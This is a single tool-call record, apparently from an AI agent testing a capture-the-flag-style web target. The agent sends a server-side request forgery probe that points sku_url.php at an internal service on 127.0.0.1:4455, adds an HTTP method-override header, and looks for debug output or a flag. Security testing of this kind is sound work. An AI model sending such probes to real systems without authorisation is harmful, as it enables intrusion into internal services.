# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 对内部API端点进行HTTP方法篡改与Content-Type Fuzz测试

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 观察响应是否包含异常错误、调试信息或flag字符串","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"X-HTTP-Method-Override: PUT\nContent-Type: application/json","method":"POST","post-params":"url=http://127.0.0.1:4455/sku_transfer","show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_url.php"},"human_readable_thought":"对内部API端点进行HTTP方法篡改与Content-Type Fuzz测试","identifier":"ssrf_internal_api_method_fuzz","next_movements":[{"id":"vuln_exploit","op":"doing"}]}
```

